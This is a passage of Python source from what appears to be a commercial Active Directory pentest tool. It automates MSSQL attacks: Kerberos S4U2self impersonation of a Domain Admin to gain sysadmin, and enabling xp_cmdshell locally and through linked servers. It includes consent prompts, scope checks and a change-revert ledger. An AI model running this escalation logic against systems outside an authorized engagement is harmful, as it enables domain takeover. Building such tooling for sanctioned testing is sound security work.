    if not is_pivoting_enabled(shell):
        return
    try:
        probed_hosts = getattr(shell, "_mssql_pivot_probed_hosts", None)
        if not isinstance(probed_hosts, set):
            probed_hosts = set()
            shell._mssql_pivot_probed_hosts = probed_hosts
        dedup_key = (
            str(domain or "").strip().lower(),
            str(host or "").strip().lower(),
        )
        if dedup_key in probed_hosts:
            print_info_debug(
                "Skipping MSSQL pivot probe: already attempted from "
                f"{mark_sensitive(host, 'hostname')} this session."
            )
            return
        probed_hosts.add(dedup_key)

        execution_path = MssqlExecutionPath(
            mode="linked_xpcmd" if linked_server else "xp_cmdshell",
            linked_server=linked_server,
            identity=identity,
        )
        check_pivot_reachability_via_mssql(
            shell,
            domain=domain,
            host=host,
            username=username,
            password=password,
            execution_path=execution_path,
            # This is an automatic background hook off a graph-driven attack
            # step, not an operator-driven takeover — don't chain into an
            # unrelated "owned" escalation offer.
            offer_post_pivot_owned_followup=False,
            # Scan-config pivoting.enabled already IS the consent for this
            # automatic path.
            consent_default_override=True,
        )
    except Exception as exc:  # noqa: BLE001 - best-effort, must never break the caller
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning(
            f"MSSQL pivot probe raised for {mark_sensitive(host, 'hostname')}: {exc}."
        )


def _load_mssql_host_alias_inventory(
    shell: MssqlShell, domain: str
) -> dict[str, list[str]]:
    """Return the workspace IP <-> hostname map for one domain (best-effort).

    Reuses :func:`load_workspace_ip_hostname_inventory` (massdns +
    network-reachability reports) so the SPN-ownership gate bridges an
    IP-form MSSQL target to its resolved FQDN exactly as the rest of the
    runtime does. Never raises — an unreadable/absent workspace yields ``{}``.
    """
    from adscan_internal.services.kerberos_hostname_inventory import (  # noqa: PLC0415
        load_workspace_ip_hostname_inventory,
    )

    try:
        workspace_dir = _get_workspace_dir(shell)
        domains_dir = str(getattr(shell, "domains_dir", "") or "")
        if not workspace_dir or not domains_dir:
            return {}
        return load_workspace_ip_hostname_inventory(
            workspace_dir=workspace_dir,
            domains_dir=domains_dir,
            domain=domain,
        )
    except Exception as exc:  # noqa: BLE001 - degrade to no-inventory
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return {}


def _service_account_owns_mssql_spn(
    shell: MssqlShell, *, domain: str, host: str, service_account: str
) -> bool:
    """Return True when ``service_account`` owns an ``MSSQLSvc/<host>`` SPN.

    Cheap precondition read from the workspace collector graph (no new LDAP):
    the principal we authenticated to MSSQL as must be the account running the
    SQL Server service for the S4U2self + altservice trick to work. We match the
    SPN's host portion against the target host (FQDN, short name, or NetBIOS),
    not the port, so ``MSSQLSvc/breachdc.breach.vl:1433`` and
    ``MSSQLSvc/breachdc.breach.vl`` both qualify.

    The host match is **alias-aware**: when the MSSQL connection target is an
    IP (the common case for HTB/VPN runs) and the owned SPN is FQDN-based, the
    raw token compare can never match (``10.129.13.221`` vs
    ``breachdc.breach.vl``). We therefore expand BOTH the target host and each
    SPN host into their alias key sets via the canonical
    :func:`expand_host_aliases` (IP <-> short <-> FQDN <-> ``HOST$``), bridged
    through the workspace's resolved IP <-> hostname inventory, and compare the
    sets. This mirrors the IP->FQDN resolution the downstream mint step already
    performs, so the gate never rejects a path the mint step could satisfy.

    Emits a structured ``--debug`` skip reason distinguishing the three
    negative realities (account not in collector data / owns zero MSSQLSvc SPNs
    / owns MSSQLSvc SPN(s) but none matched the target host after alias
    resolution) so a false-skip is diagnosable from the recording alone.
    """
    from adscan_internal.services.domain_controller_classifier import (  # noqa: PLC0415
        expand_host_aliases,
    )

    marked_user = mark_sensitive(service_account, "user")
    marked_host = mark_sensitive(host, "hostname")
    try:
        service = None
        if hasattr(shell, "_get_graph_service"):
            service = shell._get_graph_service()  # type: ignore[attr-defined]
        if service is None or not hasattr(service, "get_user_node_by_samaccountname"):
            print_info_debug(
                f"mssql s4u2self gate: graph service unavailable; cannot verify "
                f"MSSQLSvc SPN ownership for {marked_user} on {marked_host}."
            )
            return False
        node = service.get_user_node_by_samaccountname(domain, service_account)
        if not isinstance(node, dict):
            print_info_debug(
                f"mssql s4u2self gate: account {marked_user} not found in collector "
                f"data for domain {mark_sensitive(domain, 'domain')} — cannot verify "
                f"MSSQLSvc SPN ownership on {marked_host}."
            )
            return False
        # ``get_user_node_by_samaccountname`` (local_graph_service._find_node)
        # returns the FLATTENED properties dict directly, so ``serviceprincipalnames``
        # is a top-level key — NOT nested under ``properties``. Handle both shapes
        # defensively so a future node-with-nested-properties return still resolves.
        props = (
            node.get("properties") if isinstance(node.get("properties"), dict) else node
        )
        spns = props.get("serviceprincipalnames") or []
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return False

    # Collect the MSSQLSvc SPNs the account actually owns (host portion, no port).
    mssql_spn_hosts: list[str] = []
    for spn in spns:
        spn_str = str(spn or "").strip()
        if not spn_str.lower().startswith("mssqlsvc/"):
            continue
        spn_host = spn_str.split("/", 1)[1].split(":", 1)[0].strip()
        if spn_host:
            mssql_spn_hosts.append(spn_host)

    if not mssql_spn_hosts:
        print_info_debug(
            f"mssql s4u2self gate: account {marked_user} found in collector data but "
            f"owns zero MSSQLSvc SPNs — skipping S4U2self offer on {marked_host}."
        )
        return False

    host_token = str(host or "").strip()
    if not host_token:
        return False

    # Alias-aware comparison: expand the target host and each SPN host into the
    # canonical key sets, bridged via the workspace IP <-> hostname inventory so
    # an IP-form MSSQL target matches an FQDN-form SPN (and vice versa).
    inventory = _load_mssql_host_alias_inventory(shell, domain)
    target_keys = expand_host_aliases(host_token, ip_hostname_inventory=inventory)
    for spn_host in mssql_spn_hosts:
        spn_keys = expand_host_aliases(spn_host, ip_hostname_inventory=inventory)
        if target_keys & spn_keys:
            return True

    alias_attempted = bool(inventory)
    # Bracket-free SPN list: Rich would parse a leading "[" as console markup
    # and silently drop the line (CLAUDE.md: square-brackets-eat-markup rule).
    owned_spn_display = mark_sensitive(
        ", ".join(f"MSSQLSvc/{h}" for h in mssql_spn_hosts), "text"
    )
    print_info_debug(
        f"mssql s4u2self gate: account {marked_user} owns MSSQLSvc SPNs "
        f"{owned_spn_display} but none matched target host {marked_host} "
        f"(alias resolution {'attempted' if alias_attempted else 'unavailable'}) "
        f"— skipping S4U2self offer."
    )
    return False


def _select_domain_admin_for_s4u2self(shell: MssqlShell, *, domain: str) -> str | None:
    """Offer the operator a Domain Admin to impersonate; Administrator first.

    ``Administrator`` is offered as the default because the built-in account is
    the one most likely mapped to MSSQL ``sysadmin`` via
    ``BUILTIN\\Administrators``. Non-interactive runs auto-resolve to the
    default index via the centralized prompt helper (never blocks CI).
    """
    from adscan_core.output import questionary_select_index  # noqa: PLC0415
    from adscan_internal.cli.ldap import get_domain_admins  # noqa: PLC0415

    admins = [a for a in (get_domain_admins(shell, domain) or []) if str(a).strip()]
    if not admins:
        return None

    # Order so the built-in Administrator (if present) is the default pick.
    ordered: list[str] = sorted(
        set(admins),
        key=lambda a: (0 if a.strip().lower() == "administrator" else 1, a.lower()),
    )
    if len(ordered) == 1:
        return ordered[0]

    idx = _prompt_events.ask_as("mssql.select_domain_admin_for_s4u2self", questionary_select_index)(
        title=(
            f"Select a Domain Admin to impersonate via S4U2self "
            f"on {mark_sensitive(domain, 'domain')}:"
        ),
        options=ordered,
        default_idx=0,
        shell=shell,
    )
    if idx is None:
        return None
    return ordered[idx]


def _render_s4u2self_offer_panel(
    *, domain: str, host: str, service_account: str
) -> None:
    """Premium panel explaining the S4U2self → Domain Admin escalation offer."""
    from rich.console import Group  # noqa: PLC0415
    from rich.table import Table  # noqa: PLC0415
    from rich.text import Text  # noqa: PLC0415

    headline = Text(
        "This principal runs the MSSQL service — it can mint its own admin ticket.",
        style="bold",
    )
    body = Table.grid(padding=(0, 2))
    body.add_column(style="dim")
    body.add_column()
    body.add_row("Service account", mark_sensitive(service_account, "user"))
    body.add_row("Service SPN", f"MSSQLSvc/{mark_sensitive(host, 'hostname')}:1433")
    body.add_row(
        "Technique",
        "Kerberos S4U2self + altservice (no delegation rights required)",
    )
    explanation = Text(
        "Because we control the service account's credentials, ADscan can request "
        "a Kerberos service ticket to its own MSSQLSvc SPN while impersonating a "
        "Domain Admin, then log back into MSSQL as that admin for instant "
        "sysadmin — skipping the dead-end low-privilege enumeration.",
        style="dim",
    )
    print_panel(
        Group(headline, Text(""), body, Text(""), explanation),
        title="🎫 MSSQL → Domain Admin via S4U2self",
        border_style="cyan",
    )


def _try_mssql_s4u2self_as_da(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    service_account_username: str,
    service_account_secret: str,
    backend: ImpacketMSSQLBackend,
    kdc_host: str | None,
    escalation_chain: set[tuple[str, str]] | None,
) -> MssqlExecutionPath | None:
    """Attempt S4U2self escalation to Domain Admin sysadmin on this MSSQL host.

    Thin Layer-2 consumer of the generic ``mint_s4u2self_ticket`` primitive.
    Returns an :class:`MssqlExecutionPath` only when a Domain Admin login was
    confirmed as sysadmin (and the recursive re-entry established execution).
    Returns ``None`` (skip, current flow unchanged) when the precondition fails,
    the operator declines, the mint fails, or the impersonated DA does not map
    to sysadmin on this box.
    """
    from adscan_core.interaction import is_non_interactive  # noqa: PLC0415
    from adscan_core.output import confirm_ask  # noqa: PLC0415
    from adscan_internal.models.domain import resolve_dc_fqdn, resolve_dc_ip  # noqa: PLC0415
    from adscan_internal.services.async_bridge import run_async_sync  # noqa: PLC0415
    from adscan_internal.services.attack_graph_service import (  # noqa: PLC0415
        upsert_netexec_privilege_edge,
    )
    from adscan_internal.services.domain_posture import get_posture  # noqa: PLC0415
    from adscan_internal.services.exploitation.s4u2self_service import (  # noqa: PLC0415
        S4U2SelfRequest,
        mint_s4u2self_ticket,
        render_s4u2self_result,
    )

    marked_host = mark_sensitive(host, "hostname")

    # --- Precondition 1: usable credential material (no ccache-only here) ---
    secret = str(service_account_secret or "").strip()
    if not secret or secret.lower().endswith(".ccache"):
        print_info_debug(
            "[mssql][s4u2self] No raw secret for the service account "
            "(ccache-only login) — cannot mint S4U2self. Skipping."
        )
        return None

    # --- Precondition 2: the principal owns the MSSQLSvc SPN on this host ---
    # The precise skip reason (account not found / zero MSSQLSvc SPNs / owned
    # but host mismatch after alias resolution) is logged inside the gate.
    if not _service_account_owns_mssql_spn(
        shell, domain=domain, host=host, service_account=service_account_username
    ):
        return None

    # --- DC/KDC resolution (FQDN SPN enforced inside the primitive) ---
    domains_data = getattr(shell, "domains_data", None)
    domain_record = (
        domains_data.get(domain) or {} if isinstance(domains_data, dict) else {}
    )
    dc_ip = kdc_host or resolve_dc_ip(domain_record)
    if not dc_ip:
        print_info_debug(
            "[mssql][s4u2self] No DC/KDC IP resolved for the domain — skipping."
        )
        return None
    kdc_fqdn = resolve_dc_fqdn(domain_record, target_domain=domain)

    # --- Premium offer + gating: the policy's objective sets the default ---
    # (domain compromise: Yes; full assessment: asks, and an unattended run
    # declines the impersonation).
    _render_s4u2self_offer_panel(
        domain=domain, host=host, service_account=service_account_username
    )
    default_yes = policy_settings.aims_at_domain_compromise(shell)
    if is_non_interactive(shell):
        proceed = default_yes
        print_info_debug(
            f"[mssql][s4u2self] Non-interactive; auto-resolving offer to "
            f"{'Yes' if proceed else 'No'} (domain_compromise_objective={default_yes})."
        )
    else:
        proceed = _prompt_events.ask_as("mssql.try_mssql_s4u2self_as_da", confirm_ask)(
            "Mint a Kerberos ticket impersonating a Domain Admin and log into "
            f"MSSQL on {marked_host} as that admin?",
            default=default_yes,
        )
    if not proceed:
        print_info("Skipping S4U2self escalation; continuing with the normal flow.")
        return None

    # --- Domain Admin selection (Administrator offered first) ---
    da_user = _select_domain_admin_for_s4u2self(shell, domain=domain)
    if not da_user:
        print_warning(
            "No Domain Admin available to impersonate; continuing with the normal flow."
        )
        return None

    # --- Recursion guard ---
    chain = set(escalation_chain or set())
    chain_key = (str(host).strip().lower(), str(da_user).strip().lower())
    if chain_key in chain:
        print_info_debug(
            "[mssql][s4u2self] Escalation already attempted for "
            f"{mark_sensitive(da_user, 'user')} on {marked_host}; not recursing."
        )
        return None
    chain.add(chain_key)

    # --- Resolve the SPN host EXACTLY as the (re-entry) MSSQL backend will ---
    # Impacket searches the ccache for ``MSSQLSvc/<remoteName>:<port>`` where
    # ``remoteName`` is ``normalize_kerberos_target_hostname(host, domain)``
    # (see ImpacketMSSQLBackend.__init__). The minted ST sname MUST match that
    # string verbatim or impacket falls through to a fresh TGS-REQ that the KDC
    # rejects with KDC_ERR_S_PRINCIPAL_UNKNOWN. We therefore reuse the backend's
    # own ``_kerberos_remote_name`` as the SPN host.
    from adscan_internal.services._kerberos_spn import (  # noqa: PLC0415
        is_ip_address,
    )

    spn_host = getattr(backend, "_kerberos_remote_name", None) or host
    if is_ip_address(spn_host):
        # No FQDN recoverable for the MSSQL host — a Kerberos SPN cannot bind to
        # an IP (the ticket would be rejected with no visible Kerberos error).
        resolved_fqdn = resolve_dc_fqdn(domain_record, target_domain=domain)
        if resolved_fqdn and not is_ip_address(resolved_fqdn):
            spn_host = resolved_fqdn
        else:
            print_warning(
                "Cannot build an FQDN MSSQLSvc SPN for this host (only an IP is "
                "known) — skipping S4U2self escalation."
            )
            return None

    target_spn = f"MSSQLSvc/{spn_host}:1433"
    posture_snapshot = None
    try:
        if isinstance(domains_data, dict):
            posture_snapshot = get_posture(domains_data, domain=domain)
    except Exception as posture_exc:
        telemetry.capture_exception(posture_exc)
        print_exception(exception=posture_exc)

    workspace_dir = _get_workspace_dir(shell)
    from adscan_core.workspace_runtime_files import ticket_dir_path  # noqa: PLC0415

    # In memory on the appliance (workspace sealing); the same directory elsewhere.
    tickets_dir = ticket_dir_path(os.path.join(workspace_dir, shell.domains_dir, domain, "tickets"))
    os.makedirs(tickets_dir, exist_ok=True)
    ccache_out = os.path.join(
        tickets_dir, f"s4u2self_{da_user}_{host}.ccache".replace("/", "_")
    )

    print_info(
        f"Minting Kerberos ST: impersonate {mark_sensitive(da_user, 'user')} "
        f"→ {mark_sensitive(target_spn, 'hostname')}"
    )
    mint_result = run_async_sync(
        mint_s4u2self_ticket(
            S4U2SelfRequest(
                domain=domain,
                service_account=service_account_username,
                impersonate_user=da_user,
                target_spn=target_spn,
                dc_ip=dc_ip,
                kdc_fqdn=kdc_fqdn,
                password=None if is_hash_authentication(secret) else secret,
                nt_hash=secret if is_hash_authentication(secret) else None,
                posture_snapshot=posture_snapshot,
                ccache_output_path=ccache_out,
            )
        )
    )
    render_s4u2self_result(mint_result)
    if not mint_result.success or not mint_result.ccache_path:
        print_warning(
            "S4U2self ticket mint did not succeed; continuing with the normal flow."
        )
        return None

    # --- Re-login as the DA via the minted ccache + recursive re-entry ---
    print_info(
        f"Logging into MSSQL on {marked_host} as "
        f"{mark_sensitive(da_user, 'user')} via the minted ticket."
    )
    # The re-entry backend derives remoteName from this ``host`` via the same
    # normalize helper. When the original host was an IP we resolved an FQDN for
    # the SPN above; pass that FQDN as the re-entry host so its ccache lookup
    # (``MSSQLSvc/<remoteName>:1433``) matches the minted ST exactly.
    reentry_host = host if not is_ip_address(host) else spn_host
    reentry = run_mssql_postauth_workflow(
        shell,
        domain=domain,
        host=reentry_host,
        username=da_user,
        password=mint_result.ccache_path,  # .ccache secret → Kerberos login
        escalation_chain=chain,
    )

    if isinstance(reentry, dict) and reentry.get("execution_available"):
        # Confirmed DA → sysadmin → execution path established.
        try:
            # Source = the service account WE control (e.g. svc_mssql), NOT the
            # impersonated DA — the edge must extend the owned→Tier0 kill chain
            # (low-priv → DC = CRITICAL). Recording da_user as source would emit
            # ``Administrator → DC`` which is structural noise (Domain Breaker →
            # anything = INFO) and disconnected from the owned set. The
            # impersonated DA is captured as edge metadata instead.
            upsert_netexec_privilege_edge(
                shell,
                domain,
                username=service_account_username,
                relation="MssqlS4U2selfEscalation",
                target_ip=dc_ip,
                target_hostname=kdc_fqdn or host,
                notes_extra={
                    "impersonated_user": da_user,
                    "technique": "S4U2self+altservice",
                },
            )
        except Exception as edge_exc:
            telemetry.capture_exception(edge_exc)
            print_exception(exception=edge_exc)
        print_success(
            f"S4U2self escalation succeeded: {mark_sensitive(da_user, 'user')} "
            f"is sysadmin on {marked_host}."
        )
        # The re-entry already ran the full xp_cmdshell → exec chain; signal the
        # caller to stop the low-priv flow here.
        return MssqlExecutionPath(
            mode=str(reentry.get("execution_mode") or "xp_cmdshell"),
            linked_server=reentry.get("linked_server"),  # type: ignore[arg-type]
            identity=da_user,
        )

    print_warning(
        f"Impersonated Domain Admin {mark_sensitive(da_user, 'user')} did not map "
        f"to sysadmin on {marked_host}. Falling back to the normal flow. "
        "(Trying additional Domain Admins is a possible follow-up.)"
    )
    return None


def _verify_xp_cmdshell_executable(
    backend: ImpacketMSSQLBackend,
    *,
    domain: str,
    username: str,
    secret: str,
) -> bool:
    """Return True when the current login can actually invoke ``xp_cmdshell`` now.

    ``xp_cmdshell`` reading as ENABLED does NOT imply the current principal can
    use it: a non-sysadmin login needs an explicit ``EXECUTE`` grant on the
    object AND a configured proxy account. When either is missing, the option
    still reports enabled yet every invocation returns ``The EXECUTE permission
    was denied on the object 'xp_cmdshell'`` (or a proxy-account error). A
    permission lookup like ``HAS_PERMS_BY_NAME`` can return 1 yet still fail at
    invocation time (missing proxy account), so the only reliable signal is a
    single minimal invocation through the existing backend, classified by
    success/failure. The probe issues a benign ``echo`` one-liner — the same
    kind of benign command the backend already uses for its validation checks.

    Args:
        backend: Authenticated MSSQL backend bound to the target host.
        domain: Authentication domain for the current credential.
        username: sAMAccountName / login used for the connection.
        secret: Password, NT hash, or ``.ccache`` path (Kerberos).

    Returns:
        True if the benign invocation succeeded (xp_cmdshell is usable by the
        current principal); False on EXECUTE-permission-denied, proxy-account
        error, or any other failure (caller falls through to remaining checks).
    """
    try:
        probe = backend.execute_command(
            domain=domain,
            username=username,
            secret=secret,
            command="echo adscan_xp_probe",
            timeout=60,
        )
    except Exception as exc:  # noqa: BLE001 - any failure means "not usable now"
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return False
    return bool(getattr(probe, "success", False))


def _get_env_change_ledger(shell: MssqlShell) -> Any:
    """Return the shell-scoped environment-change ledger, or None when absent.

    Single accessor mirroring the SeImpersonate producer
    (:func:`run_mssql_takeover_da_workflow`) so both xp_cmdshell registration and
    revert resolve the ledger the same way.
    """
    return ledger_or_warn(shell)


def _consent_enable_xp_cmdshell(
    shell: MssqlShell, *, marked_target: str, is_linked: bool
) -> bool:
    """Ask the operator before enabling ``xp_cmdshell`` on a client SQL Server.

    Enabling ``xp_cmdshell`` is a configuration change on the assessed server.
    ADscan now registers it in the environment-change ledger and reverts it at
    scan end, but the operator still consents first. Non-interactive engagements
    proceed by default — the money-path convention for post-exploitation
    (mirroring the poisoning job): the client engaged ADscan for an active
    pentest and the change is auto-reverted. An interactive run must get an
    explicit ``yes`` (default ``No``).

    Args:
        shell: The MSSQL shell (threaded so the non-interactive predicate can see
            ``shell.auto`` / the session command type).
        marked_target: The already ``mark_sensitive``-wrapped target label
            (host, or the linked-server name).
        is_linked: Whether the target is a linked server (affects the wording).

    Returns:
        True to proceed with the enable, False to leave the configuration alone.
    """
    scope_label = "linked server" if is_linked else "host"
    # Step-through attack-path run: approving the step approved the technique,
    # not this configuration change, so the change gets its own approve-or-skip
    # at the console (no answer = skip). Outside step mode the policy below holds.
    from adscan_internal.services.attack_path_execution_run import (  # noqa: PLC0415
        get_active_execution_run,
    )

    run = get_active_execution_run(shell)
    if run is not None:
        decision = run.confirm_environment_change(
            f"Enable xp_cmdshell on {scope_label} {marked_target}? This changes the "
            "SQL Server configuration so commands can run; ADscan records it and "
            "reverts it at scan end.",
            change_kind="mssql_xp_cmdshell_enabled",
        )
        if decision is not None:
            return decision
    if is_non_interactive(shell):
        print_info_debug(
            "Non-interactive engagement — proceeding to enable xp_cmdshell on "
            f"{scope_label} {marked_target} (registered in the cleanup ledger and "
            "reverted at scan end)."
        )
        return True
    return _prompt_events.ask_as("mssql.consent_enable_xp_cmdshell", confirm_ask)(
        f"Enable xp_cmdshell on {scope_label} {marked_target}? This modifies the "
        "SQL Server configuration; ADscan reverts it at scan end.",
        default=False,
    )


@dataclass
class _LocalXpEnableOutcome:
    """Result of ensuring LOCAL ``xp_cmdshell`` is enabled on an instance.

    Carries everything the ad-hoc monolith's revert closure and the reusable
    per-instance primitive both need to decide whether WE changed the server and
    how to restore it.
    """

    xp_enabled: bool
    enabled_by_us: bool
    original_advanced_on: bool
    local_change_id: str | None
    declined: bool


@dataclass
class _LinkedXpEnableOutcome:
    """Result of ensuring ``xp_cmdshell`` is enabled on a LINKED server."""

    enabled: bool
    change_id: str | None
    declined: bool
    outside_scope: bool = False


def _refuse_linked_server_outside_scope(
    shell: MssqlShell,
    backend: ImpacketMSSQLBackend,
    *,
    domain: str,
    linked_server: str,
    username: str,
    secret: str,
    action: str,
) -> bool:
    """Keep an attack step from acting THROUGH a link whose host is out of scope.

    A command sent ``AT [link]`` runs on the linked host, so the step acts on
    that host's domain. Its host comes from this instance's ``sys.servers`` (a
    local read) and is judged by the engagement-scope SSOT; a bare name or IP is
    resolved through the instance's domain inventory, and a host whose domain
    still cannot be determined is outside the scope. Returns True when the step was
    refused (one operator line and a ``withheld`` record, nothing sent).
    """
    from adscan_internal.services.engagement_scope import (  # noqa: PLC0415
        linked_server_target_verdict,
        refuse_outside_scope,
    )

    try:
        data_source = backend.linked_server_data_source(
            linked_server, domain=domain, username=username, secret=secret
        )
    except Exception as exc:  # noqa: BLE001 - an unread data source is undetermined
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        data_source = ""
    # ``domain`` is the domain of the instance holding the link: its computer
    # inventory resolves a data source that is a bare name or an IP.
    verdict = linked_server_target_verdict(
        shell, data_source=data_source, collecting_domain=domain
    )
    if verdict.allowed:
        return False
    refuse_outside_scope(
        shell,
        relation=action,
        out_domain=verdict.host_domain,
        surface="mssql_linked_server",
        path_domain=domain,
        to_label=verdict.host or linked_server,
        source_domain=domain,
    )
    return True


def _ensure_xp_cmdshell_enabled_local(
    shell: MssqlShell,
    backend: ImpacketMSSQLBackend,
    *,
    domain: str,
    host: str,
    username: str,
    secret: str,
    marked_host: str,
    marked_user: str,
    currently_enabled: bool,
) -> _LocalXpEnableOutcome:
    """Consent + ledger-register + enable LOCAL ``xp_cmdshell`` if disabled (SSOT).

    Single source of truth for the "the option is off, so enabling it is an
    ACTUAL configuration change" path shared by the ad-hoc post-auth workflow
    (:func:`run_mssql_postauth_workflow`) and the reusable attack-step primitive
    (:func:`execute_xp_cmdshell_on_instance`). When the option is already ON this
    is a no-op that reports ``enabled_by_us=False`` (the client's config is left
    untouched). When disabled it reads the pre-enable advanced-options state,
    gates the enable behind operator consent, registers the change in the cleanup
    ledger BEFORE touching the server, then attempts the enable — resolving the
    ledger record as a confirmed no-op on a denied enable so no phantom change is
    reported.

    Returns:
        A :class:`_LocalXpEnableOutcome` describing the resulting state.
    """
    if currently_enabled:
        return _LocalXpEnableOutcome(
            xp_enabled=True,
            enabled_by_us=False,
            original_advanced_on=False,
            local_change_id=None,
            declined=False,
        )

    # Capture the pre-enable advanced-options state so a later revert can restore
    # it exactly (a box that already had advanced options on must be left that
    # way). Best-effort: an unreadable state reverts to off in this session and
    # is recorded as unknown in the ledger.
    try:
        _, original_advanced_on = backend._read_xp_cmdshell_state(
            domain=domain,
            username=username,
            secret=secret,
            timeout=30,
        )
        advanced_recorded = True
    except Exception as exc:  # noqa: BLE001 - state read is best-effort
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        original_advanced_on = False
        # The ledger records "unknown", never an assumed value.
        advanced_recorded = False

    # We only reach here when the PRE-state is disabled, so enabling is an ACTUAL
    # change: gate it behind operator consent and register it in the cleanup
    # ledger BEFORE touching the server (so a crash mid-enable is covered by the
    # ledger's session-died guarantee).
    if not _consent_enable_xp_cmdshell(shell, marked_target=marked_host, is_linked=False):
        print_info(
            f"Operator declined enabling xp_cmdshell on {marked_host}; "
            "leaving the SQL Server configuration untouched."
        )
        return _LocalXpEnableOutcome(
            xp_enabled=False,
            enabled_by_us=False,
            original_advanced_on=bool(original_advanced_on),
            local_change_id=None,
            declined=True,
        )

    ledger = _get_env_change_ledger(shell)
    local_change_id: str | None = None
    if ledger is not None:
        try:
            local_change_id = ledger.register_change(
                kind="mssql_xp_cmdshell_enabled",
                domain=domain,
                target=host,
                detail={
                    "host": host,
                    "linked_server": None,
                    "original_xp_cmdshell": False,
                    "original_advanced_options": (
                        bool(original_advanced_on) if advanced_recorded else None
                    ),
                    # The login that enabled it, so a later run of this
                    # workspace can undo the change from this record alone.
                    "executor_username": str(username or ""),
                    "executor_domain": str(domain or ""),
                },
                method="sp_configure",
                change_class=CHANGE_CLASS_AUTO_REVERT,
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)

    print_info_debug(
        f"xp_cmdshell is disabled on {marked_host}; attempting to enable it "
        f"as {marked_user} (succeeds for sysadmin / serveradmin / ALTER SETTINGS)."
    )
    enable_result = backend.enable_xp_cmdshell(
        domain=domain,
        username=username,
        secret=secret,
        timeout=60,
    )
    if enable_result.success:
        print_info_debug(f"xp_cmdshell enable attempt succeeded on {marked_host}.")
        print_warning(
            f"[bold]xp_cmdshell enabled[/bold] on {marked_host} "
            "(SQL Server configuration modified - reverted at scan end)."
        )
        return _LocalXpEnableOutcome(
            xp_enabled=True,
            enabled_by_us=True,
            original_advanced_on=bool(original_advanced_on),
            local_change_id=local_change_id,
            declined=False,
        )

    # Lacking ALTER SETTINGS is the common, expected outcome for a low-priv
    # login — it is not fatal, but the operator must SEE why command execution is
    # unavailable (a debug-only line reads like a silent success). The batch fails
    # atomically (no partial config change), so the environment is provably
    # untouched: DISCARD the write-ahead ledger record rather than resolving it as
    # a confirmed revert, which would report a change that never happened.
    reason = parse_xp_cmdshell_enable_failure_reason(
        enable_result.stderr or enable_result.stdout or ""
    )
    if reason:
        print_error(
            f"xp_cmdshell enable failed on {marked_host}: "
            f"{mark_sensitive(reason, 'detail')} — command execution via "
            "xp_cmdshell is unavailable for this login."
        )
        print_info_debug(
            "xp_cmdshell enable attempt failed on "
            f"{marked_host}: {mark_sensitive(reason, 'detail')}."
        )
    else:
        print_error(
            f"xp_cmdshell enable failed on {marked_host} — insufficient SQL "
            "privileges (ALTER SETTINGS / RECONFIGURE not held by this login)."
        )
        print_info_debug(
            f"xp_cmdshell enable attempt was not confirmed on {marked_host}."
        )
    if ledger is not None and local_change_id:
        try:
            ledger.discard_change(local_change_id)
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
    return _LocalXpEnableOutcome(
        xp_enabled=False,
        enabled_by_us=False,
        original_advanced_on=bool(original_advanced_on),
        local_change_id=None,
        declined=False,
    )


def _ensure_xp_cmdshell_enabled_linked(
    shell: MssqlShell,
    backend: ImpacketMSSQLBackend,
    *,
    domain: str,
    host: str,
    linked_server: str,
    username: str,
    secret: str,
) -> _LinkedXpEnableOutcome:
    """Consent + ledger-register + enable ``xp_cmdshell`` on a LINKED server (SSOT).

    Single source of truth for the linked-server enable shared by the ad-hoc
    post-auth workflow's linked loop and the reusable primitive. The linked
    server's pre-state cannot be read cheaply from here, so
    ``original_xp_cmdshell`` is recorded as ``None`` (unknown) and the revert
    disables unconditionally — the common case is a disabled link we are
    unlocking for execution.

    Returns:
        A :class:`_LinkedXpEnableOutcome`; ``enabled=True`` only when our enable
        was confirmed (the caller then tracks ``change_id`` for revert).
    """
    marked_link = mark_sensitive(linked_server, "hostname")
    if _refuse_linked_server_outside_scope(
        shell,
        backend,
        domain=domain,
        linked_server=linked_server,
        username=username,
        secret=secret,
        action="xp_cmdshell through a linked server",
    ):
        return _LinkedXpEnableOutcome(
            enabled=False, change_id=None, declined=False, outside_scope=True
        )
    if not _consent_enable_xp_cmdshell(shell, marked_target=marked_link, is_linked=True):
        print_info(
            f"Operator declined enabling xp_cmdshell on linked server "
            f"{marked_link}; leaving its configuration untouched."
        )
        return _LinkedXpEnableOutcome(enabled=False, change_id=None, declined=True)

    print_info(f"Attempting linked-server xp_cmdshell enablement on {marked_link}.")
    # Register BEFORE the enable (crash-safety).
    linked_ledger = _get_env_change_ledger(shell)
    linked_change_id: str | None = None
    if linked_ledger is not None:
        try:
            linked_change_id = linked_ledger.register_change(
                kind="mssql_xp_cmdshell_enabled",
                domain=domain,
                target=linked_server,
                detail={
                    "host": host,
                    "linked_server": linked_server,
                    "original_xp_cmdshell": None,
                    "original_advanced_options": None,
                    "enabled_via_linked_from": host,
                    "executor_username": str(username or ""),
                    "executor_domain": str(domain or ""),
                },
                method="sp_configure_at_link",
                change_class=CHANGE_CLASS_AUTO_REVERT,
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
    link_enable = backend.enable_xp_cmdshell(
        domain=domain,
        username=username,
        secret=secret,
        linked_server=linked_server,
        timeout=60,
    )
    if not link_enable.success:
        print_warning(
            "Linked-server xp_cmdshell enablement was not confirmed on "
            f"{marked_link}."
        )
        # The enable did not take — the linked server's config is untouched, so
        # DISCARD the write-ahead ledger record rather than reporting a change
        # that never happened (which would inflate the client cleanup appendix).
        if linked_ledger is not None and linked_change_id:
            try:
                linked_ledger.discard_change(linked_change_id)
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)
        return _LinkedXpEnableOutcome(enabled=False, change_id=None, declined=False)

    return _LinkedXpEnableOutcome(
        enabled=True, change_id=linked_change_id, declined=False
    )


@dataclass
class XpCmdshellExecResult:
    """Outcome of running one ``xp_cmdshell`` command on a single MSSQL instance.

    Returned by :func:`execute_xp_cmdshell_on_instance` — the reusable
    per-instance primitive the attack-path ``XpCmdshell`` step drives. It maps
